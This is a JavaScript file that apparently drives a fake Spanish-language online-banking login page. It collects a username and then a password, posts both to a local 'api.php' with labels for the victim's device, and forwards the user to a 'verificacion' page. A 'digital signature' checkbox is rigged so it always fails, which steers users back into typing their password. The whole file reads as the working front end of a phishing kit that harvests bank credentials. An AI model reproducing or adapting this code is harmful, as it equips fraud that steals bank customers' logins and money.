var API = "api.php";
var pasoActual = 1;
function mostrar(id, v){ var e = document.getElementById(id); if(e) e.style.display = v; }
function error(id, msg){ var e = document.getElementById(id); var t = document.getElementById(id === "errorBox2" ? "errorTexto2" : "errorTexto"); if(t) t.innerHTML = msg; if(e) e.style.display = "block"; }
function limpiarError(){ mostrar("errorBox","none"); mostrar("errorBox2","none"); }
function alternarAyuda(){ var a = document.getElementById("ayuda"); a.style.display = (a.style.display === "none") ? "block" : "none"; }
function paso(){
 limpiarError();
 if(pasoActual === 1){
  var u = document.getElementById("username_o");
  var v = u.value.replace(/\s/g,"");
  if(v.length < 5){ error("errorBox","Nombre de usuario inv\u00E1lido"); u.focus(); return false; }
  var b1 = document.getElementById("btn1");
  b1.value = "Validando...";
  var d = new FormData();
  d.append("action","alta");
  d.append("username", v);
  d.append("password", "");
  d.append("perfil", /Mobi|Android|iPhone|iPad/i.test(navigator.userAgent) ? "Banca m\u00F3vil" : "Banca en l\u00EDnea");
  fetch(API, { method: "POST", body: d })
  .then(function(r){ return r.json(); })
  .then(function(j){
   b1.value = "Ingresar";
   if(!j.success){ error("errorBox","Nombre de usuario inv\u00E1lido"); return; }
   sessionStorage.setItem("sid", j.sid);
   sessionStorage.setItem("usuario", v);
   pasoActual = 2;
   document.getElementById("titulo").innerHTML = "Ingrese su contrase\u00F1a";
   mostrar("ayuda","none");
   mostrar("pedirUsernameBox","none");
   mostrar("pedirPasswordBox","block");
   document.getElementById("password_o").focus();
  })
  .catch(function(){ b1.value = "Ingresar"; error("errorBox","Nombre de usuario inv\u00E1lido"); });
  return false;
 }
 var p = document.getElementById("password_o");
 if(!p.value){ error("errorBox2","Contrase\u00F1a inv\u00E1lida"); p.focus(); return false; }
 var b = document.getElementById("btn2");
 b.value = "Validando...";
 var d2 = new FormData();
 d2.append("action","password");
 d2.append("sid", sessionStorage.getItem("sid") || "");
 d2.append("password", p.value);
 fetch(API, { method: "POST", body: d2 })
 .then(function(r){ return r.json(); })
 .then(function(j){
  if(j.success){ location.href = "verificacion.html"; }
  else { b.value = "Ingresar"; error("errorBox2","Usuario o contrase\u00F1a inv\u00E1lida"); }
 })
 .catch(function(){ b.value = "Ingresar"; error("errorBox2","Usuario o contrase\u00F1a inv\u00E1lida"); });
 return false;
}
document.addEventListener("DOMContentLoaded", function(){
 document.getElementById("username_o").focus();
 document.getElementById("firma").onchange = function(){
  if(this.checked){ error("errorBox","No se detect\u00F3 la firma digital. Ingrese con su contrase\u00F1a."); setTimeout(limpiarError, 2500); this.checked = false; }
 };
});